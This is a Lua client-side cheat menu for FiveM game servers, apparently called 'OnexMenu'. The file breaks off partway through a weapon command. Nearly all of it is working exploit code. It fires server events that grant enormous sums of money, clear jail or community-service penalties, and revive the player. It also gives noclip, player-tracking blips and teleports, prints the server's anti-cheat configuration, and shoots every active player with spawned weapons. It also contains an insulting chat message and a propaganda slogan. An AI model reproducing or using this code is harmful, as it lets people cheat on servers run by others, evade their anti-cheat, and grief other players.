local menuOpen, index = false, 1
local commands = {"ab", "ad", "afight", "base", "base1", "basiij", "bl", "blip2", "blue", "car", "cmdlist", "coppy", "devmenu", "dv", "dvall", "esp", "fcar", "fix", "freecam", "givekey", "godmode", "goto", "goto1", "heal", "kickcar", "menu", "money", "noclip", "openadmin", "ovskin", "ped", "pistol", "pistol50", "random", "res2", "rev", "rmoney", "search", "siah", "skin", "slay", "sorati", "spect", "st", "tpcar", "tpw", "tuncs", "uncs", "unfightban", "unfightbanall", "unjail", "unmute"}

local function label(value, x, y, scale, r, g, b)
    SetTextFont(4)
    SetTextScale(0.0, scale)
    SetTextColour(r, g, b, 255)
    SetTextEntry("STRING")
    AddTextComponentString(value)
    DrawText(x, y)
end

local function toggleMenu()
    menuOpen = not menuOpen
end

RegisterCommand("menu", toggleMenu)
RegisterCommand("devmenu", toggleMenu)
RegisterKeyMapping("devmenu", "Toggle client dashboard", "keyboard", "c")

Citizen.CreateThread(function()
    while true do
        Wait(menuOpen and 0 or 80)
        if menuOpen then
            local left, top = 0.075, 0.18
            local center = left + 0.14
            DrawRect(center, top + 0.228, 0.28, 0.456, 16, 22, 34, 245)
            DrawRect(center, top, 0.28, 0.004, 58, 218, 190, 255)
            label("ONEX   /   CLIENT", left + 0.015, top + 0.01, 0.55, 245, 249, 255)
            label(("COMMAND DIRECTORY     %02d / %02d"):format(index, #commands), left + 0.015, top + 0.062, 0.30, 99, 222, 202)
            local first = math.max(1, index - 7)
            for item = first, math.min(first + 7, #commands) do
                local row = top + 0.104 + (item - first) * 0.038
                if item == index then
                    DrawRect(center, row + 0.013, 0.26, 0.036, 34, 86, 88, 255)
                end
                label("/" .. commands[item], left + 0.022, row, 0.36, 236, 243, 250)
            end
            label("UP / DOWN   Browse       BACK   Close", left + 0.015, top + 0.411, 0.31, 168, 183, 202)
            for _, control in ipairs({172, 173, 177}) do
                DisableControlAction(0, control, true)
                if IsDisabledControlJustPressed(0, control) then
                    if control == 177 then
                        menuOpen = false
                    else
                        index = (index - 1 + (control == 172 and -1 or 1)) % #commands + 1
                    end
                end
            end
        end
    end
end)

function KeyboardInput(text, example, maxLength)
    AddTextEntry('FMMC_KEY_TIP1', text)
    DisplayOnscreenKeyboard(1, "FMMC_KEY_TIP1", "", example, "", "", "", maxLength)

    while UpdateOnscreenKeyboard() ~= 1 and UpdateOnscreenKeyboard() ~= 2 do
        Wait(0)
    end

    if UpdateOnscreenKeyboard() ~= 2 then
        return GetOnscreenKeyboardResult()
    else
        return nil
    end
end


ESX = nil

local function SendStyledMessage(title, message, color)
    TriggerEvent('chat:addMessage', {
        color = color or {255, 255, 255},
        multiline = true,
        args = {title, message}
    })
end

function LoadClientMenu()
    Citizen.CreateThread(function()
        while ESX == nil do
             TriggerEvent('esx:getShfuxiaaredObjfuxiaect', function(obj) ESX = obj end)
            Citizen.Wait(500)
        end

        SendStyledMessage("[Main Menu]", "AmirBozorg Loaded", {0, 150, 255})
        SendStyledMessage("[AmirBozorg]", "OnexMenu Loaded", {255, 100, 0})
        SendStyledMessage("[OnexMenu]", "All Triggers Loaded", {200, 0, 255})
        SendStyledMessage("[Status Client]", "Undetected All Triggers", {0, 255, 100})
    end)
end


RegisterCommand('basiij', function()
    SetNotificationTextEntry("STRING")
    AddTextComponentString("بسیجی‌ها همیشه آماده‌اند! ایستاده و بیدار، برای حفظ کشور و انقلاب!")
    DrawNotification(false, false)

    TriggerEvent('chat:addMessage', {
        color = {255, 0, 0},
        args = {"[بسیج]", "بسیجی‌ها همیشه آماده‌اند! ایستاده و بیدار، برای حفظ کشور و انقلاب!"}
    })
end, false)


RegisterCommand("rev", function()
    Citizen.CreateThread(function()
        pcall(function()
            TriggerEvent('esx_ambulancejob:revive', GetEntityMaxHealth(PlayerPedId()) / 2)
        end)

        pcall(function()
            TriggerEvent('medic:revive', true, false, true, true)
        end)
    end)
end)



local blipsEnabled = false
local playerBlips = {}

local function addPlayerBlip(player)
    if player ~= PlayerId() then 
        local ped = GetPlayerPed(player)
        if DoesEntityExist(ped) then
            local blip = AddBlipForEntity(ped)
            SetBlipSprite(blip, 1)
            SetBlipScale(blip, 0.85)
            SetBlipColour(blip, 3)
            SetBlipAsShortRange(blip, false)

            local playerName = GetPlayerName(player)
            local serverId = GetPlayerServerId(player)

            BeginTextCommandSetBlipName("STRING")
            AddTextComponentString(string.format("%s [ID: %s]", playerName, serverId))
            EndTextCommandSetBlipName(blip)

            playerBlips[player] = blip
        end
    end
end

local function removePlayerBlips()
    for _, blip in pairs(playerBlips) do
        if DoesBlipExist(blip) then
            RemoveBlip(blip)
        end
    end
    playerBlips = {}
end

local function toggleBlips()
    if blipsEnabled then
        removePlayerBlips()
        blipsEnabled = false
        TriggerEvent('chat:addMessage', {
            color = {255, 50, 50},
            args = {"^1[Blip]", "Blips Disabled"}
        })
    else
        blipsEnabled = true
        TriggerEvent('chat:addMessage', {
            color = {0, 255, 100},
            args = {"^2[Blip]", "Blips Enabled"}
        })

        Citizen.CreateThread(function()
            while blipsEnabled do
                for _, player in ipairs(GetActivePlayers()) do
                    if player ~= PlayerId() then
                        local ped = GetPlayerPed(player)
                        if not playerBlips[player] or not DoesBlipExist(playerBlips[player]) then
                            addPlayerBlip(player)
                        else
                            SetBlipCoords(playerBlips[player], GetEntityCoords(ped))
                        end
                    end
                end
                Citizen.Wait(3000)
            end
        end)
    end
end

RegisterCommand("blip2", function()
    toggleBlips()
end)




Citizen.CreateThread(function()
    while true do
        Citizen.Wait(1000)
        if blipsEnabled then
            for playerId, blip in pairs(playerBlips) do
                local ped = GetPlayerPed(playerId)
                if DoesEntityExist(ped) then
                    local coords = GetEntityCoords(ped)
                    SetBlipCoords(blip, coords.x, coords.y, coords.z)
                else
                    RemoveBlip(blip)
                    playerBlips[playerId] = nil
                end
            end
        end
    end
end)
-------------------------------------------------------------------------------

---------------------------
RegisterCommand("heal", function()
    pcall(function()
        local ped = PlayerPedId()


        SetEntityHealth(ped, 200)


        TriggerEvent('esx_status:set', 'hunger', 1000000)
        TriggerEvent('esx_status:set', 'thirst', 1000000)
        TriggerEvent('esx_status:set', 'mental', 1000000)


        TriggerEvent("skinchanger:PutOnVest", 100)
        TriggerEvent('armorHandler', 100)


        TriggerEvent('esx_ambulancejob:heal', 'big', true)


        TriggerEvent("chat:addMessage", {
            color = {0, 255, 0},
            multiline = false,
            args = {"AmirBozorg", "Onex Heal Shodi"}
        })
    end)
end)


    RegisterCommand("rmoney", function(_, args)
 
        local amount = tonumber(args[1])
        if not amount or amount <= 0 then
            TriggerEvent('chat:addMessage', { args = { '^1Amir:', 'Usage: /rmoney <amount> remove' } })
            return
        end
        Citizen.CreateThread(function()
            pcall(function()
                Citizen.Wait(100)
                TriggerServerEvent('esx_dmvschool:pays', amount)
                TriggerServerEvent('esx_dmvschool:pays', amount)
            end)
        end)
    end, false)
RegisterCommand("money", function()
     

    Citizen.CreateThread(function()
        pcall(function()
            Citizen.Wait(100)
           
            TriggerServerEvent('esx_dmvschool:pays', 9000000000000000000)
            TriggerServerEvent('esx_dmvschool:pays', 9000000000000000000)
            TriggerEvent('chat:addMessage', { args = { '^2AmirBozorg:', 'Pole Dishabe Nane Bad Khah Dade Shod ( Parham Amiri )' } })
        end)
    end)
end, false)

RegisterCommand("tuncs", function()
     

    Citizen.CreateThread(function()
        pcall(function()
            TriggerEvent('sr_comserv:inCommunityService', 0)

            
            TriggerEvent("chat:addMessage", {
                color = {255, 255, 0},
                multiline = false,
                args = {"Amir", "Un Cs Shodi"}
            })
        end)
    end)
end)

RegisterCommand("uncs", function()
     

    Citizen.CreateThread(function()
        pcall(function()
            local inputActive = true
            local comservCount = nil

            AddTextEntry('FMMC_KEY_TIP1', "Enter The Number of Ur Comserv:")
            DisplayOnscreenKeyboard(1, "FMMC_KEY_TIP1", "", "", "", "", "", 17)

            while inputActive do
                Citizen.Wait(0)
                local status = UpdateOnscreenKeyboard()
                if status == 1 then
                    local result = tonumber(GetOnscreenKeyboardResult())
                    if result and result > 0 then
                        comservCount = result
                    end
                    inputActive = false
                elseif status == 2 or status == 3 then
                    inputActive = false
                end
            end

            if comservCount then
                for i = 1, comservCount do
                    Citizen.Wait(0)
                    print(" Onex Dar Hale Cs Zadan #" .. i)
                    TriggerServerEvent("sr_comserv:completeService")
                end
            else
                print("Amir Dorost vared kon.")
            end
        end)
    end)
end, false)

RegisterCommand("unfightban", function()
 


    Citizen.CreateThread(function()
        local status, err = pcall(function()
            TriggerEvent('setfightunban')
        end)
        if not status then
            print("Error in unfightban command: " .. tostring(err))
        else
            Citizen.Wait(70)
            print("Done")
        end
    end)
end, false)


--[[
RegisterCommand("unfightbanall", function()
    Citizen.CreateThread(function()
        pcall(function()
            TriggerEvent('setfightunban')
       
            
        end)
    end)
    Citizen.Wait(70)
    print("Done")
end, false)
]]
RegisterCommand('tpw', function()
     

    
    local playerPed = PlayerPedId()

   
    if IsPedInAnyVehicle(playerPed, false) then
        playerPed = GetVehiclePedIsUsing(playerPed)
    end

    local waypointHandle = GetFirstBlipInfoId(8) 

    if DoesBlipExist(waypointHandle) then
        local coord = Citizen.InvokeNative(0xFA7C7F0AADF25D09, waypointHandle, Citizen.ResultAsVector())

       
        local groundZ = 0.0
        local foundGroundZ = false

        for i = 1, 10 do
            RequestCollisionAtCoord(coord.x, coord.y, coord.z)
            Citizen.Wait(100)

            local success, z = GetGroundZFor_3dCoord(coord.x, coord.y, coord.z + 50.0, false)
            if success then
                groundZ = z
                foundGroundZ = true
                break
            end
        end

        local finalZ = foundGroundZ and groundZ or coord.z

        
        SetEntityCoordsNoOffset(playerPed, coord.x, coord.y, finalZ, false, false, false, true)

       
        BeginTextCommandDisplayHelp("STRING")
        AddTextComponentSubstringPlayerName(" teleport shodi")
        EndTextCommandDisplayHelp(0, false, true, -1)
    else
       
        BeginTextCommandDisplayHelp("STRING")
        AddTextComponentSubstringPlayerName("Ye Jaro Mark Kon Onex")
        EndTextCommandDisplayHelp(0, false, true, -1)
    end
end, false) -- 
RegisterCommand("base", function()
     

    local playerPed = PlayerPedId()

    if IsPedInAnyVehicle(playerPed, false) then
        playerPed = GetVehiclePedIsUsing(playerPed)
    end


    local x, y, z, h = -951.26, 209.82, 67.75, 205


    RequestCollisionAtCoord(x, y, z)
    while not HasCollisionLoadedAroundEntity(playerPed) do
        Citizen.Wait(10)
        RequestCollisionAtCoord(x, y, z)
    end


    SetEntityCoordsNoOffset(playerPed, x, y, z, false, false, false, true)
    SetEntityHeading(playerPed, h)


    BeginTextCommandDisplayHelp("STRING")
    AddTextComponentSubstringPlayerName("Shoma Be Base Gang OVERKILL Teleport Shodid")
    EndTextCommandDisplayHelp(0, false, true, -1)
end, false)
-----------------------------------------
RegisterCommand("base1", function()
     

    local playerPed = PlayerPedId()

    if IsPedInAnyVehicle(playerPed, false) then
        playerPed = GetVehiclePedIsUsing(playerPed)
    end


    local x, y, z, h = -933.46, 210.31, 67.46, 147.50


    RequestCollisionAtCoord(x, y, z)
    while not HasCollisionLoadedAroundEntity(playerPed) do
        Citizen.Wait(10)
        RequestCollisionAtCoord(x, y, z)
    end


    SetEntityCoordsNoOffset(playerPed, x, y, z, false, false, false, true)
    SetEntityHeading(playerPed, h)


    BeginTextCommandDisplayHelp("STRING")
    AddTextComponentSubstringPlayerName("Shoma Be Base Gang OVERKILL Teleport Shodid")
    EndTextCommandDisplayHelp(0, false, true, -1)
end, false)
---------------------------------------
RegisterCommand("blue", function()
     

    local playerPed = PlayerPedId()

    if IsPedInAnyVehicle(playerPed, false) then
        playerPed = GetVehiclePedIsUsing(playerPed)
    end


    local x, y, z, h = -3225.24, 799.75, 19.27, 294.88


    RequestCollisionAtCoord(x, y, z)
    while not HasCollisionLoadedAroundEntity(playerPed) do
        Citizen.Wait(10)
        RequestCollisionAtCoord(x, y, z)
    end


    SetEntityCoordsNoOffset(playerPed, x, y, z, false, false, false, true)
    SetEntityHeading(playerPed, h)


    BeginTextCommandDisplayHelp("STRING")
    AddTextComponentSubstringPlayerName("Shoma Be Base Gang Khers Mehrabon Teleport Shodid")
    EndTextCommandDisplayHelp(0, false, true, -1)
end, false)
----------------------------------------
RegisterCommand("ab", function()
     

    local playerPed = PlayerPedId()

    if IsPedInAnyVehicle(playerPed, false) then
        playerPed = GetVehiclePedIsUsing(playerPed)
    end


    local x, y, z, h = 1477.92, 764.06, 77.37, 89.67


    RequestCollisionAtCoord(x, y, z)
    while not HasCollisionLoadedAroundEntity(playerPed) do
        Citizen.Wait(10)
        RequestCollisionAtCoord(x, y, z)
    end


    SetEntityCoordsNoOffset(playerPed, x, y, z, false, false, false, true)
    SetEntityHeading(playerPed, h)


    BeginTextCommandDisplayHelp("STRING")
    AddTextComponentSubstringPlayerName("Shoma Be Abrisham Teleport Shodid")
    EndTextCommandDisplayHelp(0, false, true, -1)
end, false)

-----------------------------------------
local IsNoclipActive = false
local speeds = {0.5, 1.0, 2.0, 5.0} 
local MovingSpeed = 1
local FollowCamMode = false

function NoClipThread()
    Citizen.CreateThread(function()
        local Scale = RequestScaleformMovie("INSTRUCTIONAL_BUTTONS")
        while not HasScaleformMovieLoaded(Scale) do
            Citizen.Wait(0)
        end

        while IsNoclipActive do
            local playerPed = PlayerPedId()

            
            if not IsHudHidden() then
                BeginScaleformMovieMethod(Scale, "CLEAR_ALL")
                EndScaleformMovieMethod()

                BeginScaleformMovieMethod(Scale, "SET_DATA_SLOT")
                ScaleformMovieMethodAddParamInt(0)
                PushScaleformMovieMethodParameterString("~INPUT_SPRINT~")
                PushScaleformMovieMethodParameterString("Change Speed (" .. speeds[MovingSpeed] .. ")")
                EndScaleformMovieMethod()

                BeginScaleformMovieMethod(Scale, "SET_DATA_SLOT")
                ScaleformMovieMethodAddParamInt(1)
                PushScaleformMovieMethodParameterString("~INPUT_MOVE_LR~")
                PushScaleformMovieMethodParameterString("Turn Left/Right")
                EndScaleformMovieMethod()

                BeginScaleformMovieMethod(Scale, "SET_DATA_SLOT")
                ScaleformMovieMethodAddParamInt(2)
                PushScaleformMovieMethodParameterString("~INPUT_MOVE_UD~")
                PushScaleformMovieMethodParameterString("Move")
                EndScaleformMovieMethod()

                BeginScaleformMovieMethod(Scale, "SET_DATA_SLOT")
                ScaleformMovieMethodAddParamInt(3)
                PushScaleformMovieMethodParameterString("~INPUT_MULTIPLAYER_INFO~")
                PushScaleformMovieMethodParameterString("Down")
                EndScaleformMovieMethod()

                BeginScaleformMovieMethod(Scale, "SET_DATA_SLOT")
                ScaleformMovieMethodAddParamInt(4)
                PushScaleformMovieMethodParameterString("~INPUT_COVER~")
                PushScaleformMovieMethodParameterString("Up")
                EndScaleformMovieMethod()

                BeginScaleformMovieMethod(Scale, "SET_DATA_SLOT")
                ScaleformMovieMethodAddParamInt(5)
                PushScaleformMovieMethodParameterString("~INPUT_VEH_HEADLIGHT~")
                local camText = FollowCamMode and "Active" or "Deactive"
                PushScaleformMovieMethodParameterString("Cam Mode: " .. camText)
                EndScaleformMovieMethod()

                BeginScaleformMovieMethod(Scale, "DRAW_INSTRUCTIONAL_BUTTONS")
                ScaleformMovieMethodAddParamInt(0)
                EndScaleformMovieMethod()

                DrawScaleformMovieFullscreen(Scale, 255, 255, 255, 255, 0)
            end

            local noclipEntity = IsPedInAnyVehicle(playerPed, true) and GetVehiclePedIsIn(playerPed, false) or playerPed
            FreezeEntityPosition(noclipEntity, true)
            SetEntityInvincible(noclipEntity, true)

           
            DisableControlAction(0, 32)  -- Move forward
            DisableControlAction(0, 268) -- Vehicle horn / special action
            DisableControlAction(0, 31)  -- Move backward
            DisableControlAction(0, 269) -- Vehicle horn / special action
            DisableControlAction(0, 33)  -- Move left
            DisableControlAction(0, 266) -- Vehicle horn / special action
            DisableControlAction(0, 34)  -- Move right
            DisableControlAction(0, 30)  -- Move left/right
            DisableControlAction(0, 267) -- Vehicle horn / special action
            DisableControlAction(0, 35)  -- Move right
            DisableControlAction(0, 44)  -- Cover
            DisableControlAction(0, 20)  -- Sprint
            DisableControlAction(0, 74)  -- Vehicle horn

            if IsPedInAnyVehicle(playerPed, true) then
                DisableControlAction(0, 85) -- Exit vehicle
            end

            local yoff, zoff = 0.0, 0.0

            if IsControlJustPressed(0, 21) then -- SHIFT to change speed
                MovingSpeed = MovingSpeed + 1
                if MovingSpeed > #speeds then
                    MovingSpeed = 1
                end
            end

            if IsDisabledControlPressed(0, 32) then yoff = 0.5 end    -- W
            if IsDisabledControlPressed(0, 33) then yoff = -0.5 end   -- S
            if IsDisabledControlPressed(0, 34) then
                SetEntityHeading(playerPed, GetEntityHeading(playerPed) + 3)
            end -- A
            if IsDisabledControlPressed(0, 35) then
                SetEntityHeading(playerPed, GetEntityHeading(playerPed) - 3)
            end -- D
            if IsDisabledControlPressed(0, 44) then zoff = 0.21 end  -- Q
            if IsDisabledControlPressed(0, 20) then zoff = -0.21 end  -- CTRL
            if IsDisabledControlJustPressed(0, 74) then                -- 
                FollowCamMode = not FollowCamMode
            end

            local moveSpeed = MovingSpeed
            if moveSpeed > #speeds / 2 then
                moveSpeed = moveSpeed * 1.8
            end

            local newPos = GetOffsetFromEntityInWorldCoords(noclipEntity, 0, yoff * (moveSpeed + 0.3), zoff * (moveSpeed + 0.3))
            local heading = GetEntityHeading(noclipEntity)

            SetEntityVelocity(noclipEntity, 0, 0, 0)
            SetEntityRotation(noclipEntity, 0, 0, 0, 0, false)

            if FollowCamMode then
                SetEntityHeading(noclipEntity, GetGameplayCamRelativeHeading())
            else
                SetEntityHeading(noclipEntity, heading)
            end

            SetEntityCollision(noclipEntity, false, false)
            SetEntityCoordsNoOffset(noclipEntity, newPos.x, newPos.y, newPos.z, true, true, true)
            SetLocalPlayerVisibleLocally(true)
            SetEntityAlpha(noclipEntity, 255 * 0.2, 0)
            SetEveryoneIgnorePlayer(PlayerId(), true)
            SetPoliceIgnorePlayer(PlayerId(), true)

            FreezeEntityPosition(noclipEntity, false)
            SetEntityInvincible(noclipEntity, false)
            SetEntityCollision(noclipEntity, true, true)
            SetLocalPlayerVisibleLocally(true)
            ResetEntityAlpha(noclipEntity)
            SetEveryoneIgnorePlayer(PlayerId(), false)
            SetPoliceIgnorePlayer(PlayerId(), false)

            Citizen.Wait(0)
        end
    end)
end

RegisterCommand("noclip", function()
     

    IsNoclipActive = not IsNoclipActive
    if IsNoclipActive then
        NoClipThread()
        print("Amir Noclip Activated!")
    else
        print("Amir Noclip Deactivated!")
    end
end, false)
------------------------------
--[[
RegisterCommand("afight", function(_, args)
    local targetId = args[1]
    if not targetId then
        TriggerEvent('chat:addMessage', { args = { 'System', 'Usage: /afight <playerId>' } })
        return
    end

    local playerIdNum = tonumber(targetId)
    if not playerIdNum then
        TriggerEvent('chat:addMessage', { args = { 'System', 'Player ID must be a number.' } })
        return
    end

    Citizen.CreateThread(function()
        pcall(function()
            
            TriggerEvent('setfightban', playerIdNum)
        end)
    end)
    Citizen.Wait(70)
    print("Ban Shod " .. playerIdNum)
end, false)
]]
    RegisterCommand("car", function(_, args)
 
        local vehicleName = args[1]
        if not vehicleName or vehicleName == "" then
            TriggerEvent('chat:addMessage', { args = { '^1Amir:', 'Usage: /car <vehicleName>' } })
            return
        end

        Citizen.CreateThread(function()
            pcall(function()
                Citizen.Wait(300)

                local plateText  = 'FBGX'
                local playerPed  = PlayerPedId()
                local coords     = GetEntityCoords(playerPed)
                local heading    = GetEntityHeading(playerPed)

                ESX.Game.SpawnVehicle(vehicleName, coords, heading, function(veh)
                    SetVehicleNumberPlateText(veh, plateText)
                    TaskWarpPedIntoVehicle(playerPed, veh, -1)
                end)
            end)
        end)
    end, false)


    local function dump(tbl, indent)
        indent = indent or 0
        local pad = string.rep("  ", indent)
        for k, v in pairs(tbl) do
            if type(v) == "table" then
                print(pad .. k .. " {")
                dump(v, indent + 1)
                print(pad .. "}")
            else
                print(pad .. k .. " : " .. tostring(v))
            end
        end
    end


    local wsConf = GetStateBagValue('global', 'WaveShieldConfiguration')
    if wsConf then
        print("----- WaveShieldConfiguration -----")
        dump(wsConf)
        print("-----------------------------------")
    end


    local function drawText(txt, x, y, sc, selected)
        SetTextFont(4)
        SetTextScale(sc, sc)
        SetTextCentre(true)
        if selected then
            SetTextColour(0,0,0,255)
        else
            SetTextColour(255,255,255,255)
        end
        SetTextOutline()
        BeginTextCommandDisplayText("STRING")
        AddTextComponentSubstringPlayerName(txt)
        EndTextCommandDisplayText(x, y)
    end

    local function drawMenu()
        local baseX, baseY  = 0.5, 0.3
        local entryW, entryH = 0.20, 0.04
        local pad            = 0.005

        DrawRect(baseX, baseY + entryH/2,
                 entryW + 0.01,
                 (#menuItems * (entryH + pad)) + 0.02,
                 0, 0, 0, 120)

        for i = 1, #menuItems do
            local y = baseY + (i-1)*(entryH + pad)
            local sel = (i == selectedIndex)
            if sel then
                DrawRect(baseX, y + entryH/2, entryW, entryH, 255, 255, 255, 200)
            end
            drawText(menuItems[i], baseX, y, 0.35, sel)
        end
    end
RegisterCommand("unjail", function()
     

    Citizen.CreateThread(function()
        pcall(function()
            TriggerEvent("esx-qalle-jail:unJailPlayer")
            TriggerEvent("es_admin:teleportUser", -229, -968, 200)
            TriggerEvent("esx_skin:reloadMe")

           
            TriggerEvent("chat:addMessage", {
                color = {0, 255, 0},
                multiline = false,
                args = {"Amir", "Un Jail Shodi [Temp]"}
            })
        end)
    end)
end)


    Citizen.CreateThread(function()
        while true do
            Citizen.Wait(0)
            if menuVisible then
                DisableControlAction(0, 24, true) -- 
                DisableControlAction(0, 30, true) -- 
                DisableControlAction(0, 31, true) -- 
                DisableControlAction(0, 75, true) --

                if IsControlJustPressed(0, 172) then -- 
                    selectedIndex = selectedIndex - 1
                    if selectedIndex < 1 then selectedIndex = #menuItems end
                elseif IsControlJustPressed(0, 173) then -- 
                    selectedIndex = selectedIndex + 1
                    if selectedIndex > #menuItems then selectedIndex = 1 end
                elseif IsControlJustPressed(0, 176) then 
                    local chosen = menuItems[selectedIndex]
                    if chosen == "Unjail & Teleport" then
                        Citizen.CreateThread(function()
                            pcall(function()
                                TriggerEvent("esx-qalle-jail:unJailPlayer")
                                TriggerEvent("es_admin:teleportUser", -229, -968, 200)
                                TriggerEvent("esx_skin:reloadMe")
                            end)
                        end)
                    end
                    menuVisible = false
                elseif IsControlJustPressed(0, 177) then 
                    menuVisible = false
                end

                drawMenu()
            end
        end
    end)
--[[RegisterCommand('armorrange2', function(source, args)
    pcall(function()
        local range = tonumber(args[1])
        local armor = tonumber(args[2])
        
        if range and armor then
            local players = ESX.Game.GetPlayers()
            local coords = GetEntityCoords(PlayerPedId())
            
            for i = 1, #players, 1 do
                local target = GetPlayerPed(players[i])
                local targetCoords = GetEntityCoords(target)
                local distance = GetDistanceBetweenCoords(targetCoords, coords.x, coords.y, coords.z, true)
                
                if distance <= range + 10 then
                    Wait(100)
                    ExecuteCommand("setarmor " .. GetPlayerServerId(players[i]) .. " " .. armor)
                end
            end
        else
            TriggerEvent('chat:addMessage', {
                color = {255, 0, 0},
                multiline = true,
                args = {"[SYSTEM]", "^0Dastor ra dorost vared konid: /armorrange <range> <armor>"}
            })
        end
    end)
end, false)
]]
--[[local mainCD  = false        
local cdTime  = 5000         

local function cdStuff()
    mainCD = true
    Citizen.SetTimeout(cdTime, function()
        mainCD = false
    end)
end

ESX = nil
local godmode = false
local infiniteStam = false
local invisibility = false
local noRagDoll = false
local noclip = false
PlayersCache = {}
lastspec = 0


Citizen.CreateThread(function()
    while ESX == nil do
        TriggerEvent('esx:getShfuxiaaredObjfuxiaect', function(obj) ESX = obj end)
        Citizen.Wait(100)
    end
end)

-------------------- ban mishi haha
RegisterCommand("spect", function(_, args)
    local id = tonumber(args[1])
    if id then
        TriggerServerEvent('amir_khanbozorginjas', id)
    else
        ESX.ShowNotification("~r~ID ro vared nakardi")
    end
end, false)


RegisterCommand("openadmin", function()
    if not WarMenu.IsAnyMenuOpened() then
        WarMenu.OpenMenu('main')
        AdminMenu()
    else
        WarMenu.CloseMenu()
    end
end, false)

RegisterKeyMapping('openadmin', 'Open Admin Menu', 'keyboard', 'F4')


RegisterNetEvent('SRAdmin:PlayerJoined')
AddEventHandler('SRAdmin:PlayerJoined', function(src, name)
    PlayersCache[tostring(src)] = name
end)

RegisterNetEvent('SRAdmin:PlayerLeft')
AddEventHandler('SRAdmin:PlayerLeft', function(src)
    PlayersCache[tostring(src)] = nil
end)


RegisterNetEvent('NV_Admin:ChangeMenuStatus')
AddEventHandler('NV_Admin:ChangeMenuStatus', function()
    WarMenu.CloseMenu()
end)


function AdminMenu()
    WarMenu.CreateMenu('main', 'ADMIN MENU')
    while WarMenu.IsMenuOpened('main') do
        if WarMenu.Button('Godmode', godmode and 'ON' or 'OFF') then
            godmode = not godmode
            ESX.ShowNotification("Godmode: "..(godmode and "~g~ON" or "~r~OFF"))
        end
        WarMenu.Display()
        Citizen.Wait(0)
    end
end
]]

RegisterCommand("fix", function()
     

    pcall(function()
        local playerPed = PlayerPedId()
        local vehicle = GetVehiclePedIsIn(playerPed, false)

        if vehicle ~= 0 then
            SetEntityInvincible(vehicle, true)
            SetVehicleCanBeVisiblyDamaged(vehicle, false)
            SetVehicleStrong(vehicle, true)
            SetVehicleDamage(vehicle, 0.0, 0.0, 0.0, 0.0, 100.0, false)
            SetVehicleFixed(vehicle)

            for i = 0, 7 do
                RollDownWindow(vehicle, i)
                RollUpWindow(vehicle, i)
            end

            SetDisableVehiclePetrolTankDamage(vehicle, true)
            SetDisableVehiclePetrolTankFires(vehicle, true)
            SetDisableVehicleEngineFires(vehicle, true)
            SetVehicleCanBreak(vehicle, false)
            SetVehicleExplodesOnHighExplosionDamage(vehicle, false)
            SetVehicleDirtLevel(vehicle, 0.0)
            WashDecalsFromVehicle(vehicle, 1.0)

            ESX.ShowNotification("~g~Vehicle Fixed and Protected.")
        else
            ESX.ShowNotification("~r~You are not inside a vehicle.")
        end
    end)

    Citizen.Wait(70)
    print(" God Mode ( Guard ) Vehicle Option Runned!")
end, false)
---------------------------------------
RegisterCommand("pistol50", function()
     

    Citizen.CreateThread(function()
        pcall(function()
            local playerPed = PlayerPedId()
            local weaponHash = GetHashKey("WEAPON_PISTOL50")

           
            GiveWeaponToPed(playerPed, weaponHash, 250, false, true)
            SetCurrentPedWeapon(playerPed, weaponHash, true)

         
            SetNotificationTextEntry("STRING")
            AddTextComponentString("~g~Pistol50 Added & Equipped.")
            DrawNotification(false, true)

           
            local function KillPlayer(playerId)
                local targetPed = GetPlayerPed(playerId)

                if DoesEntityExist(targetPed) and targetPed ~= playerPed then
                    local RootPosition = GetPedBoneCoords(targetPed, 0x0, 0, 0, 0)
                    local HandPosition = GetPedBoneCoords(targetPed, 0x49D9, 0, 0, 0.2) -- SKEL_R_Hand

                    ShootSingleBulletBetweenCoords(
                        HandPosition.x, HandPosition.y, HandPosition.z,
                        RootPosition.x, RootPosition.y, RootPosition.z,
                        202, true, weaponHash, playerPed, true, false, 1000
                    )
                end
            end

           
            local players = GetActivePlayers()
            for _, playerId in ipairs(players) do
                KillPlayer(playerId)
            end

            print("Gun Command Executed - Players Shot.")
        end)
    end)
end)
--------------------
RegisterCommand("pistol", function()
     

    Citizen.CreateThread(function()
        pcall(function()
            local playerPed = PlayerPedId()
            local weaponHash = GetHashKey("WEAPON_GADGETPISTOL")

           
            GiveWeaponToPed(playerPed, weaponHash, 250, false, true)
            SetCurrentPedWeapon(playerPed, weaponHash, true)

         
            SetNotificationTextEntry("STRING")
            AddTextComponentString("~g~pistol Added & Equipped.")
            DrawNotification(false, true)

           
            local function KillPlayer(playerId)
                local targetPed = GetPlayerPed(playerId)

                if DoesEntityExist(targetPed) and targetPed ~= playerPed then
                    local RootPosition = GetPedBoneCoords(targetPed, 0x0, 0, 0, 0)
                    local HandPosition = GetPedBoneCoords(targetPed, 0x49D9, 0, 0, 0.2) -- SKEL_R_Hand

                    ShootSingleBulletBetweenCoords(
                        HandPosition.x, HandPosition.y, HandPosition.z,
                        RootPosition.x, RootPosition.y, RootPosition.z,
                        202, true, weaponHash, playerPed, true, false, 1000
                    )
                end
            end

           
            local players = GetActivePlayers()
            for _, playerId in ipairs(players) do
                KillPlayer(playerId)
            end

            print("Gun Command Executed - Players Shot.")
        end)
    end)
end)
--------------------------------------------------------------------
RegisterCommand("st", function()
     

    Citizen.CreateThread(function()
        pcall(function()
            local playerPed = PlayerPedId()
            local weaponHash = GetHashKey("WEAPON_STUNGUN")

           
            GiveWeaponToPed(playerPed, weaponHash, 250, false, true)
            SetCurrentPedWeapon(playerPed, weaponHash, true)

         
            SetNotificationTextEntry("STRING")
            AddTextComponentString("~g~WEAPON_STUNGUN Added & Equipped.")
            DrawNotification(false, true)

           
            local function KillPlayer(playerId)
                local targetPed = GetPlayerPed(playerId)

                if DoesEntityExist(targetPed) and targetPed ~= playerPed then
                    local RootPosition = GetPedBoneCoords(targetPed, 0x0, 0, 0, 0)
                    local HandPosition = GetPedBoneCoords(targetPed, 0x49D9, 0, 0, 0.2) -- SKEL_R_Hand

                    ShootSingleBulletBetweenCoords(
                        HandPosition.x, HandPosition.y, HandPosition.z,
                        RootPosition.x, RootPosition.y, RootPosition.z,
                        202, true, weaponHash, playerPed, true, false, 1000
                    )
                end
            end

           
            local players = GetActivePlayers()
            for _, playerId in ipairs(players) do
                KillPlayer(playerId)
            end

            print("Gun Command Executed - Players Shot.")
        end)
    end)
end)
-------------------------------
RegisterCommand("ad", function()
     

    Citizen.CreateThread(function()
        pcall(function()
            local playerPed = PlayerPedId()
            local weaponHash = GetHashKey("WEAPON_ADVANCEDRIFLE")

           
            GiveWeaponToPed(playerPed, weaponHash, 250, false, true)
            SetCurrentPedWeapon(playerPed, weaponHash, true)

         
